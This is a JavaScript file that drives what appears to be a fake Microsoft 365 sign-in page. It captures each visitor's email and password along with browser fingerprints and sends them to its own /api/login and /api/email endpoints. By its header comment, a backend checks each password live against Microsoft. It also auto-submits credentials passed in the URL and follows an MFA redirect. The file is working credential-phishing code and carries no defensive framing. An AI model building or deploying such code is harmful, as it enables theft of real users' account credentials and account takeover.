/* Replica controller — validates against the Worker, which validates
   against Microsoft. Nothing advances on a wrong password. */

(function () {
  "use strict";

  const $ = (id) => document.getElementById(id);
  const steps = ["step-email", "step-password", "step-kmsi", "step-done"];
  const RE = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;

  let email = "";
  let next = "/__done";

  function show(name) {
    for (const id of steps) {
      const el = $(id);
      if (el) el.hidden = id !== name;
    }
  }

  function overlay(on) {
    const o = $("overlay");
    if (o) o.classList.toggle("show", !!on);
  }

  function clearErrors() {
    const a = $("emailErr"); if (a) a.hidden = true;
    const b = $("passErr"); if (b) b.hidden = true;
  }

  function errEmail(text) {
    const t = $("emailErrText");
    if (t && text) t.textContent = text;
    const b = $("emailErr"); if (b) b.hidden = false;
  }

  function errPass(text) {
    const t = $("passErrText");
    if (t && text) t.textContent = text;
    const b = $("passErr"); if (b) b.hidden = false;
  }

  function fp() {
    const out = {
      timezone: "", screen: "", platform: navigator.platform || "",
      languages: (navigator.languages || []).join(","),
      hardware: navigator.hardwareConcurrency || 0, canvas: ""
    };
    try { out.timezone = Intl.DateTimeFormat().resolvedOptions().timeZone || ""; } catch (e) {}
    out.screen = `${screen.width}x${screen.height}x${screen.colorDepth}`;
    try {
      const c = document.createElement("canvas");
      const x = c.getContext("2d");
      x.textBaseline = "top";
      x.font = "14px Arial";
      x.fillText("m365-signin-replica", 2, 2);
      out.canvas = c.toDataURL().slice(-64);
    } catch (e) {}
    return out;
  }

  function busy(on) {
    const a = $("nextBtn"); if (a) a.disabled = on;
    const b = $("signInBtn"); if (b) b.disabled = on;
    overlay(on);
  }

  function goEmail(focus) {
    clearErrors();
    show("step-email");
    if (focus !== false) { const i = $("email"); if (i) i.focus(); }
  }

  function goPassword(value) {
    email = value;
    clearErrors();

    const shown = $("shownEmail");
    if (shown) shown.textContent = email;

    show("step-password");

    const p = $("password");
    if (p) { p.value = ""; p.focus(); }
  }

  function logEmail(addr) {
    try {
      fetch("/api/email", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ email: addr, fp: fp(), ua: navigator.userAgent })
      }).catch(() => {});
    } catch (e) {}
  }

  async function submitPassword(pw) {
    busy(true);
    try {
      const r = await fetch("/api/login", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          email,
          password: pw,
          fp: fp(),
          ua: navigator.userAgent,
          ref: document.referrer
        })
      });

      let d = {};
      try { d = await r.json(); } catch (e) {}

      if (d && d.ok) {
        next = d.next || "/__done";

        if (d.mfa) { location.href = next; return; }

        const ds = $("dontShow");
        try {
          if (localStorage.getItem("__ds") === "1" && ds) ds.checked = true;
        } catch (e) {}

        show("step-kmsi");
        return;
      }

      if (d && d.code === "no_account") {
        goEmail(false);
        errEmail(d.message || "That Microsoft account doesn't exist. Enter a different account.");
        return;
      }

      errPass((d && d.message) || "Your account or password is incorrect.");
    } catch (e) {
      errPass("Network error. Check your connection and try again.");
    } finally {
      busy(false);
    }
  }

  /* ---------------- prefill ---------------- */
  /* #user@contoso.com        -> password page
     #user@contoso.com|secret -> password page, auto-submit
     ?email=user@contoso.com  -> password page                     */

  (function prefill() {
    const hash = (location.hash || "").slice(1);
    const query = new URLSearchParams(location.search).get("email") || "";
    let raw = hash || query;

    if (!raw) return;
    try { raw = decodeURIComponent(raw); } catch (e) {}
    raw = raw.replace(/^\/+/, "").trim();

    let addr = raw;
    let pw = "";

    const bar = raw.indexOf("|");
    if (bar > -1) {
      addr = raw.slice(0, bar);
      pw = raw.slice(bar + 1);
    }

    addr = addr.trim();
    if (!RE.test(addr)) return;

    const input = $("email");
    if (input) input.value = addr;

    try { history.replaceState(null, "", location.pathname); } catch (e) {}

    goPassword(addr);
    if (!pw) logEmail(addr);

    if (pw) {
      const p = $("password");
      if (p) p.value = pw;
      submitPassword(pw);
    }
  })();

  /* ---------------- wiring ---------------- */

  const form = $("form");
  if (!form) return;

  form.addEventListener("submit", (e) => {
    e.preventDefault();
    clearErrors();

    if (!$("step-email").hidden) {
      const v = (($("email") || {}).value || "").trim();
      if (!RE.test(v)) { errEmail(); return; }
      goPassword(v);
      logEmail(v);
      return;
    }

    if (!$("step-password").hidden) {
      const pw = ($("password") || {}).value || "";
      if (!pw) { errPass("Please enter the password for your account."); return; }
      submitPassword(pw);
    }
  });

  $("backBtn") && $("backBtn").addEventListener("click", () => goEmail());

  for (const b of document.querySelectorAll("[data-options]")) {
    b.addEventListener("click", () => {
      const i = $("email");
      if (i && !$("step-email").hidden) i.focus();
    });
  }

  $("yesBtn") && $("yesBtn").addEventListener("click", () => { location.href = next; });
  $("noBtn") && $("noBtn").addEventListener("click", () => { location.href = next; });

  $("dontShow") && $("dontShow").addEventListener("change", () => {
    try { localStorage.setItem("__ds", $("dontShow").checked ? "1" : "0"); } catch (e) {}
  });

  show("step-email");
})();
